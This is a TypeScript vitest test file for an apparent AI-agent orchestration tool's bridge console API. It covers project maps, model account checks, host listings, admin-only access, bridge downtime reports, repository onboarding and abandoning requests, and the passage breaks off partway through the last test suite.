import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

// The console API as `main.ts` builds it: the account routes have to reach the
// hostd the bridge was given, or Sign in and Verify answer that there is none.
const SEAT = '6ba7b810-9dad-11d1-80b4-00c04fd430c8';
const GROK_SEAT = '9f1c2a3b-4d5e-4f60-8a7b-1c2d3e4f5a6b';

/** The crew every test but the seat ones reads: an automation bot and an intake bot. */
const { DEFAULT_CREW } = vi.hoisted(() => ({
  DEFAULT_CREW: [
    { id: 'bot-flow', name: 'janedoe-openadlc-flow', role: 'automation' },
    { id: 'bot-intake', name: 'ottoexampleco', role: 'intake' },
  ],
}));

/** The requests table, as far as the request routes and the queue read it, and whether intake is busy. */
const stored = vi.hoisted(() => ({
  requests: [] as { id: string; state: string; createdAt: string; [key: string]: unknown }[],
  intakeBusy: false,
  settings: {} as Record<string, string>,
}));

const prerequisites = vi.hoisted(() => ({
  lease: { id: 'lease-1', state: 'leased' } as { id: string; state: string } | null,
  startBuildError: null as Error | null,
}));

vi.mock('./build-start.js', () => ({
  startBuild: vi.fn(async () => {
    if (prerequisites.startBuildError) throw prerequisites.startBuildError;
    return { taskId: 'task-2' };
  }),
}));

vi.mock('@openadlc/db', () => ({
  spendingLimits: {
    SPENDING_PROVIDERS: ['anthropic', 'openai', 'xai'],
    GLOBAL_SCOPE: 'global',
    seedGlobal: vi.fn(async () => false),
    effectiveTaskCap: vi.fn(async (_repoId: string | null, fallback: number) => fallback),
    amountOf: vi.fn(async () => null),
    refusal: vi.fn(async () => null),
    listLimits: vi.fn(async () => []),
    setLimit: vi.fn(async () => undefined),
    dollars: (amount: number) => (Number.isInteger(amount) ? `$${amount}` : `$${amount.toFixed(2)}`),
    botKind: (id: string) => `month_bot:${id}`,
    providerKind: (provider: string) => `month_provider:${provider}`,
    repoScope: (id: string) => `repo:${id}`,
    repoIdOf: (scope: string) => (scope.startsWith('repo:') ? scope.slice(5) : null),
  },

  acknowledgements: { acknowledge: vi.fn(async () => undefined), forgetBefore: vi.fn(async () => undefined) },
  audit: vi.fn(async () => undefined),
  bridgeGaps: { current: vi.fn(async () => null), dismiss: vi.fn(async () => 'none') },
  AccountInUse: class AccountInUse extends Error {},
  modelAccounts: {
    list: vi.fn(async () => []),
    get: vi.fn(async (id: string) =>
      id === SEAT
        ? { id: SEAT, provider: 'openai', kind: 'subscription', label: 'ChatGPT Pro', createdAt: '2026-09-24T00:00:00Z' }
        : id === GROK_SEAT
          ? { id: GROK_SEAT, provider: 'xai', kind: 'subscription', label: 'SuperGrok', createdAt: '2026-09-24T00:00:00Z' }
          : null,
    ),
    create: vi.fn(),
    remove: vi.fn(),
    recordVerification: vi.fn(async (id: string, check: { checkedAt: string; error: string | null }) => ({
      id,
      provider: 'openai',
      kind: 'subscription',
      label: 'ChatGPT Pro',
      createdAt: '2026-09-24T00:00:00Z',
      verifiedAt: check.checkedAt,
      verifyError: check.error,
    })),
    clearVerification: vi.fn(async () => undefined),
  },
  bots: {
    listBots: vi.fn(async () => DEFAULT_CREW),
    getBotByName: vi.fn(async () => null),
    getBotBySlot: vi.fn(async () => null),
    getBotById: vi.fn(async () => null),
    addSeat: vi.fn(),
    removeSeat: vi.fn(),
    seatRemovalRefusal: vi.fn(async () => null),
    setAppearance: vi.fn(),
    setMaxTasks: vi.fn(),
  },
  costs: {},
  hosts: {
    listHosts: vi.fn(async () => []),
    hostLoads: vi.fn(async () => new Map()),
    unclaimedTasks: vi.fn(async () => 0),
  },
  ciUsage: { listSince: vi.fn(async () => []) },
  credentials: {},
  issues: { listIssues: vi.fn(async () => []), getIssue: vi.fn(async () => null) },
  leases: {
    getLease: vi.fn(async () => prerequisites.lease),
    getActiveLease: vi.fn(async () => null),
    setLeaseState: vi.fn(async () => undefined),
    releaseUnlessWorkedUnder: vi.fn(async () => true),
    planChangeOfGate: vi.fn(async () => null),
  },
  listAudit: vi.fn(),
  mergeLines: {},
  recordEvent: vi.fn(),
  repos: {
    DEFAULT_MANIFEST_ASSET: 'manifest.json',
    addRepo: vi.fn(async (input: Record<string, unknown>) => ({ repo: { ...input, color: 'blue' }, outcome: 'added' })),
    listRepos: vi.fn(async () => [{ id: 'repo-1', name: 'openadlc-testbed' }]),
    getRepoByName: vi.fn(async (name: string) => ({ id: 'repo-1', name })),
    setProductionChoice: vi.fn(async () => undefined),
    updateRepoSettings: vi.fn(async (name: string) => ({ name, fullName: `janedoe/${name}` })),
    getHostCheck: vi.fn(async () => null),
    setHostCheck: vi.fn(async () => undefined),
    RepoNameTaken: class RepoNameTaken extends Error {},
  },
  hostCheckRuns: {
    byId: vi.fn(async (id: string) => (id === '0b6f1d1c-6c55-4c1c-9a59-1f4a4b8f2a10' ? { id, repoName: 'openadlc-testbed', prNumber: 7, state: 'failed', logTail: 'error: build failed' } : null)),
  },
  requests: {
    createRequest: vi.fn(async (input: Record<string, unknown>) => {
      const record = { id: `req-${stored.requests.length + 1}`, state: 'draft', createdAt: new Date(stored.requests.length).toISOString(), ...input };
      stored.requests.push(record);
      return { ...record };
    }),
    getRequest: vi.fn(async (id: string) => {
      const found = stored.requests.find((one) => one.id === id);
      return found ? { ...found } : null;
    }),
    findRequestByPrefix: vi.fn(async (prefix: string) => {
      const found = stored.requests.find((one) => one.id.toLowerCase().startsWith(prefix.toLowerCase()));
      return found ? { ...found } : null;
    }),
    listRequests: vi.fn(async () => [...stored.requests].reverse().map((one) => ({ ...one }))),
    listQueued: vi.fn(async () => stored.requests.filter((one) => one.state === 'queued').map((one) => ({ ...one }))),
    // Nothing here is left claimed by a restart.
    listDraftsSince: vi.fn(async () => []),
    claimQueued: vi.fn(async (id: string) => {
      const found = stored.requests.find((one) => one.id === id && one.state === 'queued');
      if (!found) return null;
      found.state = 'draft';
      return { ...found };
    }),
    updateRequest: vi.fn(async (id: string, patch: { state?: string }) => {
      const found = stored.requests.find((one) => one.id === id);
      if (!found) return null;
      if (patch.state) found.state = patch.state;
      return { ...found };
    }),
    requeue: vi.fn(async (id: string) => {
      const found = stored.requests.find((one) => one.id === id && one.state === 'draft');
      if (found) found.state = 'queued';
    }),
  },
  withAdvisoryLock: vi.fn(async (_key: string, fn: () => Promise<unknown>) => fn()),
  sessions: {},
  people: {
    approvers: vi.fn(async () => []),
    setApprovers: vi.fn(async (accounts: { login: string; id: number }[]) => accounts.map((account) => ({ githubLogin: account.login, githubUserId: account.id }))),
  },
  settings: {
    isSettingKey: vi.fn(() => true),
    getSetting: vi.fn(async (key: string) => stored.settings[key] ?? null),
    setSetting: vi.fn(async (key: string, value: string) => {
      if (value.length === 0) delete stored.settings[key];
      else stored.settings[key] = value;
    }),
    setSettings: vi.fn(async (values: Record<string, string>) => {
      for (const [key, value] of Object.entries(values)) {
        if (value.length === 0) delete stored.settings[key];
        else stored.settings[key] = value;
      }
    }),
    allSettings: vi.fn(async () => ({ ...stored.settings })),
    settingDigest: vi.fn(async (key: string) => {
      const value = stored.settings[key];
      if (value === undefined) return null;
      const { createHash } = await import('node:crypto');
      return { digest: createHash('md5').update(value).digest('hex'), head: value.slice(0, 40) };
    }),
  },
  tasks: {
    STOPPED_BY_PERSON: 'stopped by a person',
    countActiveTasksForBot: vi.fn(async () => (stored.intakeBusy ? 1 : 0)),
    seatHasRoom: vi.fn(async () => !stored.intakeBusy),
    getTask: vi.fn(async () => null),
    listTasks: vi.fn(async () => []),
    listTasksOnSubjects: vi.fn(async () => []),
    updateTaskState: vi.fn(async (id: string, state: string) => ({ id, state })),
    claimAutoRetry: vi.fn(async () => true),
  },
  threads: {
    listOpenGates: vi.fn(async () => []),
    listOpenGatesOnSubject: vi.fn(async () => []),
    listGatesForTasks: vi.fn(async () => []),
    expireGatesOfTask: vi.fn(async () => []),
    getGate: vi.fn(async () => null),
    answerGate: vi.fn(async () => null),
    reopenGate: vi.fn(async () => false),
    ensureThread: vi.fn(async () => ({ id: 'thread-1' })),
    addMessage: vi.fn(async (message: Record<string, unknown>) => message),
    listThreadsForSubject: vi.fn(async () => []),
  },
}));

import { acknowledgements, audit, bots, bridgeGaps, costs, credentials, hosts, issues,leases, modelAccounts, people, repos, requests, sessions, settings, tasks, threads, withAdvisoryLock } from '@openadlc/db';
import { resolveHumanIdsWith } from './human-ids.js';
import { reviewRulesSchema } from '@openadlc/shared';

let hostd: Server;
let bridge: Server;
let bridgeUrl: string;
/** The bridge's dispatch gate, which a test pauses. */
let pauseGate: import('./dispatch-gate.js').DispatchGate;
let asked: { method: string; url: string; secret: string | undefined }[];
/** What the hostd answers with; a test sets 500 for a hostd that is up and refuses. */
let hostdStatus: number;
/** What hostd answers for a project map's read. */
let hostdMap: Record<string, unknown>;
const assertReady = vi.fn(async (_bot: unknown, _repo: unknown): Promise<void> => undefined);
const open = vi.fn(async (_input: Record<string, unknown>) => ({ taskId: 'task-1', session: 's' }));
/** The GitHub client a bot acts through; a test gives one. */
const asBot = vi.fn(async (_bot: string): Promise<unknown> => null);
/** Told when a seat may have room for what it turned away (`StageRunner`). */
const seatFreed = vi.fn((_seat: string, _reason: string) => undefined);
/** What the console's routes leave running once they have answered; a test waits for it. */
let afterwards: import('./api.js').Afterwards;
/** What the bridge's console API was built with; a test builds another from it. */
let apiDeps: import('./api.js').ApiDeps;

beforeEach(async () => {
  const { HostdClient } = await import('./hostd-client.js');
  const { Afterwards, registerConsoleApi } = await import('./api.js');
  const { Router } = await import('./router.js');
  afterwards = new Afterwards();
  asked = [];
  hostdStatus = 200;
  hostdMap = {};
  prerequisites.lease = { id: 'lease-1', state: 'leased' };
  prerequisites.startBuildError = null;
  assertReady.mockReset().mockResolvedValue(undefined);
  open.mockClear();
  stored.requests = [];
  stored.intakeBusy = false;
  stored.settings = {};
  vi.mocked(settings.setSetting).mockClear();
  vi.mocked(settings.setSettings).mockClear();
  vi.mocked(requests.createRequest).mockClear();
  // Blocks below give these their own answers; each test starts from the
  // factory's. mockReset puts back the implementation vi.fn was made with.
  for (const shared of [
    leases.getLease,
    leases.getActiveLease,
    leases.setLeaseState,
    leases.releaseUnlessWorkedUnder,
    tasks.getTask,
    tasks.claimAutoRetry,
    tasks.listTasks,
    tasks.listTasksOnSubjects,
    tasks.updateTaskState,
    threads.listOpenGates,
    threads.listOpenGatesOnSubject,
    threads.expireGatesOfTask,
    threads.addMessage,
    bots.getBotById,
    repos.updateRepoSettings,
    repos.getRepoByName,
    repos.listRepos,
  ]) {
    vi.mocked(shared).mockReset();
  }

  hostd = createServer((request, response) => {
    asked.push({
      method: request.method ?? '',
      url: request.url ?? '',
      secret: request.headers['x-openadlc-internal-secret'] as string | undefined,
    });
    response.writeHead(hostdStatus, { 'content-type': 'application/json' });
    if (hostdStatus !== 200) {
      response.end(JSON.stringify({ error: 'boom' }));
      return;
    }
    const answer = request.url?.endsWith('/models')
      ? { models: [{ id: 'grok-4.7', createdAt: null, isDefault: true }] }
      : request.url?.startsWith('/project-maps/')
        ? hostdMap
        : { ok: true, message: 'answered: OK', checkedAt: '2026-09-24T08:00:00.000Z' };
    response.end(JSON.stringify(answer));
  });
  await new Promise<void>((resolve) => hostd.listen(0, '127.0.0.1', resolve));
  const hostdPort = (hostd.address() as AddressInfo).port;

  const router = new Router();
  pauseGate = new (await import('./dispatch-gate.js')).DispatchGate();
  apiDeps = {
    afterwards,
    dispatchGate: pauseGate,
    config: {} as never,
    hostd: new HostdClient(`http://127.0.0.1:${hostdPort}`, 'install-secret-for-the-test'),
    actors: { asBot } as never,
    invitations: {} as never,
    automation: {} as never,
    gates: {} as never,
    taskService: { assertReady, open } as never,
    threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
    onboarding: {} as never,
    webhookSetup: {} as never,
    repoSetup: {} as never,
    stageRuns: { seatFreed },
  };
  seatFreed.mockClear();
  registerConsoleApi(router, apiDeps);
  bridge = createServer((request, response) => void router.handle(request, response));
  await new Promise<void>((resolve) => bridge.listen(0, '127.0.0.1', resolve));
  bridgeUrl = `http://127.0.0.1:${(bridge.address() as AddressInfo).port}`;
});

afterEach(async () => {
  await new Promise<void>((resolve) => bridge.close(() => resolve()));
  await new Promise<void>((resolve) => hostd.close(() => resolve()));
});

describe('a promote held for a person, as its card reads it (ADR 0037)', () => {
  const run = { sha: 'abc1234def567890abc1234def567890abc12345', prNumber: 29, promoteHeldAt: '2026-11-10T01:00:00.000Z', createdAt: '2026-11-10T00:00:00.000Z', detail: 'GitHub’s plan cannot hold a reviewer.' };

  it('names the pull request it was merged from, and its issue’s title when the board holds it', async () => {
    const { heldPromoteOf } = await import('./api.js');
    const known = [
      { repoName: 'www', prNumber: 29, title: 'Rate-limit the webhook route' },
      { repoName: 'api', prNumber: 29, title: 'Another repository’s' },
    ];
    expect(heldPromoteOf(run, { name: 'www' }, 'file', known)).toEqual({
      repo: 'www',
      sha: run.sha,
      since: run.promoteHeldAt,
      fileGoverned: true,
      reason: run.detail,
      pr: 29,
      title: 'Rate-limit the webhook route',
    });
    expect(heldPromoteOf({ ...run, prNumber: null, promoteHeldAt: null, detail: null }, { name: 'www' }, null, known)).toMatchObject({ pr: null, title: null, since: run.createdAt, reason: '', fileGoverned: false });
  });
});

describe('a repository’s project map, for the Map page', () => {
  const SHA = 'abc1234def5678abc1234def5678abc1234def56';
  const VIEW = { repo: 'acme/widgets', path: '/w/maps/acme__widgets.md', commit: SHA, builtAt: '2026-11-25T10:00:00.000Z', state: 'written', error: null, triedAt: '2026-11-25T10:00:00.000Z' };
  const managed = () => vi.mocked(repos.getRepoByName).mockImplementation((async (name: string) => (name === 'widgets' ? { id: 'repo-1', name: 'widgets', fullName: 'acme/widgets' } : null)) as never);

  it('passes hostd’s view and the map through, read from its work root', async () => {
    managed();
    hostdMap = { map: VIEW, content: '# Project map: acme/widgets\n' };
    const response = await fetch(`${bridgeUrl}/v1/repos/widgets/map`);
    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({
      repo: 'acme/widgets',
      commit: SHA,
      builtAt: '2026-11-25T10:00:00.000Z',
      state: 'written',
      error: null,
      triedAt: '2026-11-25T10:00:00.000Z',
      content: '# Project map: acme/widgets\n',
    });
    expect(asked).toEqual([{ method: 'GET', url: '/project-maps/acme/widgets', secret: 'install-secret-for-the-test' }]);
  });

  it('answers no content where hostd has no map yet', async () => {
    managed();
    hostdMap = { map: { ...VIEW, commit: null, builtAt: null, state: 'never', triedAt: null }, content: null };
    const body = (await (await fetch(`${bridgeUrl}/v1/repos/widgets/map`)).json()) as Record<string, unknown>;
    expect(body).toMatchObject({ repo: 'acme/widgets', state: 'never', commit: null, content: null });
  });

  it('is 404 for a repository OpenADLC does not manage, and asks hostd nothing', async () => {
    managed();
    const response = await fetch(`${bridgeUrl}/v1/repos/gadgets/map`);
    expect(response.status).toBe(404);
    expect(((await response.json()) as { error: string }).error).toContain('not a repository OpenADLC manages: gadgets');
    expect(asked).toEqual([]);
  });

  it('is 502 with what to run when hostd does not answer', async () => {
    managed();
    hostdStatus = 500;
    const response = await fetch(`${bridgeUrl}/v1/repos/widgets/map`);
    expect(response.status).toBe(502);
    const { error } = (await response.json()) as { error: string };
    expect(error).toContain('hostd did not answer for the project map');
    expect(error).toContain('Run: openadlc doctor');
  });
});

describe('the console’s account routes', () => {
  it('check an account on the hostd the bridge was given, and keep the answer', async () => {
    const response = await fetch(`${bridgeUrl}/v1/model-accounts/${SEAT}/verify`, { method: 'POST' });

    expect(response.status).toBe(200);
    expect(asked).toEqual([
      { method: 'POST', url: `/model-accounts/${SEAT}/verify`, secret: 'install-secret-for-the-test' },
    ]);
    expect(vi.mocked(modelAccounts.recordVerification)).toHaveBeenCalledWith(SEAT, {
      checkedAt: '2026-09-24T08:00:00.000Z',
      error: null,
    });
  });

  it('list an xAI seat’s models from that hostd, which runs grok with the seat’s login', async () => {
    const response = await fetch(`${bridgeUrl}/v1/model-accounts/${GROK_SEAT}/models`);

    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({
      models: [{ id: 'grok-4.7', createdAt: null, isDefault: true }],
      aliases: ['newest:grok'],
    });
    expect(asked).toEqual([
      { method: 'GET', url: `/model-accounts/${GROK_SEAT}/models`, secret: 'install-secret-for-the-test' },
    ]);
  });
});

describe('the hosts, for Settings → Hosts', () => {
  afterEach(() => {
    vi.mocked(hosts.listHosts).mockReset().mockResolvedValue([]);
    vi.mocked(hosts.hostLoads).mockReset().mockResolvedValue(new Map());
    vi.mocked(hosts.unclaimedTasks).mockReset().mockResolvedValue(0);
  });

  it('are judged as reconcile judges them, with the tasks a silent one’s silence failed', async () => {
    const now = Date.now();
    vi.mocked(hosts.listHosts).mockResolvedValue([
      { id: 'host-1', name: 'mac', zone: null, driver: 'docker', capacityBots: 8, capacityTasks: 4, status: 'up', lastSeenAt: new Date(now - 8_000).toISOString(), cpus: 8, memoryBytes: 17179869184 },
      { id: 'host-2', name: 'old', zone: null, driver: 'local', capacityBots: 8, capacityTasks: 4, status: 'up', lastSeenAt: new Date(now - 3_600_000).toISOString(), cpus: null, memoryBytes: null },
    ]);
    vi.mocked(hosts.hostLoads).mockResolvedValue(
      new Map([
        ['host-1', { used: 2, failedSilent: 0 }],
        ['host-2', { used: 0, failedSilent: 3 }],
      ]),
    );
    vi.mocked(hosts.unclaimedTasks).mockResolvedValue(1);

    const response = await fetch(`${bridgeUrl}/v1/hosts`);
    expect(response.status).toBe(200);
    const body = (await response.json()) as { now: string; unclaimed: number; silentAfterMs: number; hosts: unknown[] };
    expect(body).toMatchObject({
      unclaimed: 1,
      silentAfterMs: 300_000,
      hosts: [
        { name: 'mac', state: 'live', used: 2, capacityTasks: 4, cpus: 8, memoryBytes: 17179869184, failedSilent: 0 },
        { name: 'old', state: 'silent', used: 0, cpus: null, memoryBytes: null, failedSilent: 3 },
      ],
    });
    expect(Number.isNaN(Date.parse(body.now))).toBe(false);
    expect(vi.mocked(hosts.hostLoads)).toHaveBeenCalledWith('the host stopped reporting');
  });

  it('are an admin’s to read', async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { authorize } = await import('./roles.js');
    const people: Record<string, 'admin' | 'user'> = { 'admin@exampleco.test': 'admin', 'user@exampleco.test': 'user' };
    const lookup = { roleOf: async (identity: string) => people[identity] ?? null, admins: async () => ['admin@exampleco.test'], refused: async () => undefined };
    const router = new Router(undefined, undefined, undefined, (method, path, identity) => authorize(lookup, method, path, identity));
    registerConsoleApi(router, apiDeps);
    const server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}/v1/hosts`;
    try {
      expect((await fetch(url, { headers: { 'x-openadlc-identity': 'user@exampleco.test' } })).status).toBe(403);
      expect(vi.mocked(hosts.listHosts)).not.toHaveBeenCalled();
      expect((await fetch(url, { headers: { 'x-openadlc-identity': 'admin@exampleco.test' } })).status).toBe(200);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});

describe('the report of how long the bridge was away', () => {
  const GAP = {
    id: 'gap-1',
    lastUpAt: '2026-11-02T14:02:00.000Z',
    backAt: '2026-11-02T14:03:10.000Z',
    tasks: [{ taskId: 'task-1', subject: 'openadlc-testbed#7', outcome: 'resumed', why: 'resumed implement on openadlc-testbed#7', backAt: '2026-11-02T14:03:10.000Z' }],
    filling: false,
  };
  const dismiss = (backAt: unknown) =>
    fetch(`${bridgeUrl}/v1/bridge/gap/dismiss`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ backAt }) });

  beforeEach(() => {
    vi.mocked(bridgeGaps.current).mockReset().mockResolvedValue(null);
    vi.mocked(bridgeGaps.dismiss).mockReset().mockResolvedValue('none');
    vi.mocked(audit).mockClear();
  });

  it('is read with how long the bridge was away and its tasks', async () => {
    vi.mocked(bridgeGaps.current).mockResolvedValue(GAP as never);
    expect(await (await fetch(`${bridgeUrl}/v1/bridge/gap`)).json()).toEqual({
      gap: { lastUpAt: GAP.lastUpAt, backAt: GAP.backAt, awayMs: 70_000, tasks: GAP.tasks, filling: false },
    });
  });

  it('says how long when nothing was resumed or orphaned', async () => {
    vi.mocked(bridgeGaps.current).mockResolvedValue({ ...GAP, tasks: [] } as never);
    expect(await (await fetch(`${bridgeUrl}/v1/bridge/gap`)).json()).toEqual({
      gap: { lastUpAt: GAP.lastUpAt, backAt: GAP.backAt, awayMs: 70_000, tasks: [], filling: false },
    });
  });

  it('says when the start is still listing its tasks', async () => {
    vi.mocked(bridgeGaps.current).mockResolvedValue({ ...GAP, tasks: [], filling: true } as never);
    expect(await (await fetch(`${bridgeUrl}/v1/bridge/gap`)).json()).toEqual({
      gap: { lastUpAt: GAP.lastUpAt, backAt: GAP.backAt, awayMs: 70_000, tasks: [], filling: true },
    });
  });

  it('is refused while the start is still listing its tasks, and stays open', async () => {
    vi.mocked(bridgeGaps.dismiss).mockResolvedValue('filling');
    const response = await dismiss(GAP.backAt);
    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toBe(
      'OpenADLC is still listing what it resumed and treated as orphaned. Dismiss it once the list is complete.',
    );
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });

  it('is nothing when none is open', async () => {
    expect(await (await fetch(`${bridgeUrl}/v1/bridge/gap`)).json()).toEqual({ gap: null });
  });

  it('is dismissed for everyone as the gap read, and audited', async () => {
    vi.mocked(bridgeGaps.dismiss).mockResolvedValue('dismissed');
    const response = await dismiss(GAP.backAt);
    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({ dismissed: true });
    expect(vi.mocked(bridgeGaps.dismiss)).toHaveBeenCalledWith(GAP.backAt, expect.any(String));
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'bridge.gap_dismissed', payload: { backAt: GAP.backAt, by: expect.any(String) } }));
  });

  it('is refused when a newer gap was merged in since it was read, and stays open', async () => {
    vi.mocked(bridgeGaps.dismiss).mockResolvedValue('replaced');
    const response = await dismiss('2026-11-02T13:00:00.000Z');
    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toBe('A newer gap was added to this report since you read it. Read it again and dismiss that.');
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });

  it('is not found when none is open, and needs the gap read', async () => {
    expect((await dismiss(GAP.backAt)).status).toBe(404);
    expect((await dismiss('not a time')).status).toBe(400);
    expect((await dismiss(undefined)).status).toBe(400);
    expect(vi.mocked(bridgeGaps.dismiss)).toHaveBeenCalledTimes(1);
  });
});

describe('a repository the app cannot reach', () => {
  const NEEDS = {
    need: 'make-public',
    title: 'The OpenADLC app is private to janedoe',
    detail: 'GitHub installs a private app only on the account that owns it, so it cannot go on exampleco yet.',
    action: { label: 'Make the app public', url: 'https://github.com/settings/apps/openadlc-janedoe/advanced' },
    steps: [{ text: 'Make the app public — only janedoe can', action: { label: 'Make the app public', url: 'https://github.com/settings/apps/openadlc-janedoe/advanced' } }],
  };
  let server: Server;
  let url: string;
  const reach = vi.fn();

  beforeEach(async () => {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    reach.mockReset();
    vi.mocked(repos.addRepo).mockClear();
    const router = new Router();
    registerConsoleApi(router, {
      config: {} as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
      appReach: {
        reach,
        clear: vi.fn(),
        installationsView: vi.fn(async () => ({ app: null, accounts: [], reason: 'no key yet' })),
      } as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  const add = (fullName: string) =>
    fetch(`${url}/v1/onboarding/repository`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ fullName }) });

  it('is not added, and the refusal says what to do and where', async () => {
    // exampleco/infra was added, and then could only fail; the app goes on first now.
    reach.mockResolvedValue({ state: 'blocked', repository: 'exampleco/infra', account: 'exampleco', ...NEEDS });

    const response = await add('https://github.com/exampleco/infra');

    expect(response.status).toBe(409);
    expect(await response.json()).toEqual({ error: 'The OpenADLC app is private to janedoe', needs: NEEDS });
    expect(reach).toHaveBeenCalledWith('exampleco/infra');
    expect(vi.mocked(repos.addRepo)).not.toHaveBeenCalled();
  });

  it('is refused, with how to allow it, on an account the install does not work in', async () => {
    const { allowFix } = await import('./app-reach.js');
    const fix = allowFix('examp1eco');
    reach.mockResolvedValue({ state: 'blocked', repository: 'examp1eco/infra', account: 'examp1eco', ...fix });

    const response = await add('examp1eco/infra');

    expect(response.status).toBe(409);
    expect(((await response.json()) as { needs: { need: string } }).needs).toMatchObject({ need: 'allow-account', title: 'examp1eco is not an account this install works in' });
    expect(vi.mocked(repos.addRepo)).not.toHaveBeenCalled();
  });

  it('lets an admin allow an account, only once they have been told what it means, and audits it', async () => {
    vi.mocked(audit).mockClear();
    const allow = (body: Record<string, unknown>) =>
      fetch(`${url}/v1/github/allowed-accounts`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

    const warned = await allow({ account: 'partnerco' });
    expect(warned.status).toBe(400);
    expect(((await warned.json()) as { error: string }).error).toContain('the crew is invited to them');
    expect(vi.mocked(settings.setSetting)).not.toHaveBeenCalledWith('allowedAccounts', expect.anything(), expect.anything());

    expect((await allow({ account: 'not a login', understood: true })).status).toBe(400);

    const allowed = await allow({ account: 'PartnerCo', understood: true });
    expect(allowed.status).toBe(200);
    expect(vi.mocked(settings.setSetting)).toHaveBeenCalledWith('allowedAccounts', 'partnerco', expect.any(String));
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'github.account_allowed', target: 'PartnerCo' }));
    stored.settings = {};
  });

  it('is added as before when GitHub could not say, which is what the typed field is for', async () => {
    reach.mockResolvedValue({ state: 'unknown', repository: 'exampleco/infra', reason: 'no key yet' });

    const response = await add('exampleco/infra');

    expect(response.status).toBe(200);
    expect(vi.mocked(repos.addRepo)).toHaveBeenCalledWith(expect.objectContaining({ fullName: 'exampleco/infra', name: 'infra' }));
  });

  it('can be asked about while somebody installs the app, by the same name the field takes', async () => {
    reach.mockResolvedValue({ state: 'reachable', repository: 'exampleco/infra', account: 'exampleco', installationId: 8 });

    const response = await fetch(`${url}/v1/github/reach?repo=${encodeURIComponent('https://github.com/exampleco/infra.git')}`);

    expect(await response.json()).toEqual({ state: 'reachable', repository: 'exampleco/infra', account: 'exampleco', installationId: 8 });
    expect(reach).toHaveBeenCalledWith('exampleco/infra');
    expect((await fetch(`${url}/v1/github/reach?repo=infra`)).status).toBe(400);
  });

  it('says where the app is installed, and nothing where the bridge does not look', async () => {
    expect(await (await fetch(`${url}/v1/github/installations`)).json()).toEqual({ app: null, accounts: [], reason: 'no key yet' });
    // The bridge the other tests start was given no way to ask.
    expect((await fetch(`${bridgeUrl}/v1/github/installations`)).status).toBe(501);
  });
});

function ask(repo = 'openadlc-testbed') {
  return fetch(`${bridgeUrl}/v1/requests`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ text: 'Add a hello world page', repo }),
  });
}

describe('abandoning a request', () => {
  // Nothing let a person drop a request: it sat in Needs you for a week, or
  // waited in the queue to be started again later.
  const abandon = (id: string) => fetch(`${bridgeUrl}/v1/requests/${id}/abandon`, { method: 'POST' });

  beforeEach(() => {
    vi.mocked(audit).mockClear();
  });

  it('takes one out of the queue for good: the queue never starts it, and starts the next', async () => {
    stored.intakeBusy = true;
    await ask();

    const response = await abandon('req-1');

    expect(response.status).toBe(200);
    expect(await response.json()).toMatchObject({ request: { id: 'req-1', state: 'abandoned' }, stopped: 0 });
    expect(vi.mocked(audit)).toHaveBeenCalledWith(expect.objectContaining({ action: 'request.abandoned', payload: expect.objectContaining({ requestId: 'req-1', from: 'queued' }) }));

    // Intake is free again: the next request starts, and the abandoned one does not.
    stored.intakeBusy = false;
    await ask();
    expect(open).toHaveBeenCalledTimes(1);
    expect(open.mock.calls[0]?.[0]).toMatchObject({ subjectRef: 'request:req-2' });
    expect(stored.requests.find((one) => one.id === 'req-1')?.state).toBe('abandoned');
    expect(await requests.claimQueued('req-1')).toBeNull();
  });

  it('refuses one that is filed or already abandoned, and one it does not know', async () => {
    stored.requests.push(
      { id: 'req-filed', state: 'filed', createdAt: new Date(0).toISOString() },
      { id: 'req-gone', state: 'abandoned', createdAt: new Date(0).toISOString() },
    );

    const filed = await abandon('req-filed');
    expect(filed.status).toBe(409);
    expect(((await filed.json()) as { error: string }).error).toBe('that request is filed, so there is nothing to abandon');
    expect((await abandon('req-gone')).status).toBe(409);
    expect((await abandon('req-none')).status).toBe(404);
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });
});

describe('a request a routine files (docs/adr/0090)', () => {
  it('is never marked as a routine’s from a request’s body', async () => {
    const response = await fetch(`${bridgeUrl}/v1/requests`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ text: 'Add a hello world page', repo: 'openadlc-testbed', routineId: '0b6f1d1c-6c55-4c1c-9a59-1f4a4b8f2a10' }),
    });
    expect(response.status).toBe(200);
    expect(requests.createRequest).toHaveBeenCalledTimes(1);
    expect(vi.mocked(requests.createRequest).mock.calls[0]?.[0]).not.toHaveProperty('routineId');
    await afterwards.settled();
  });

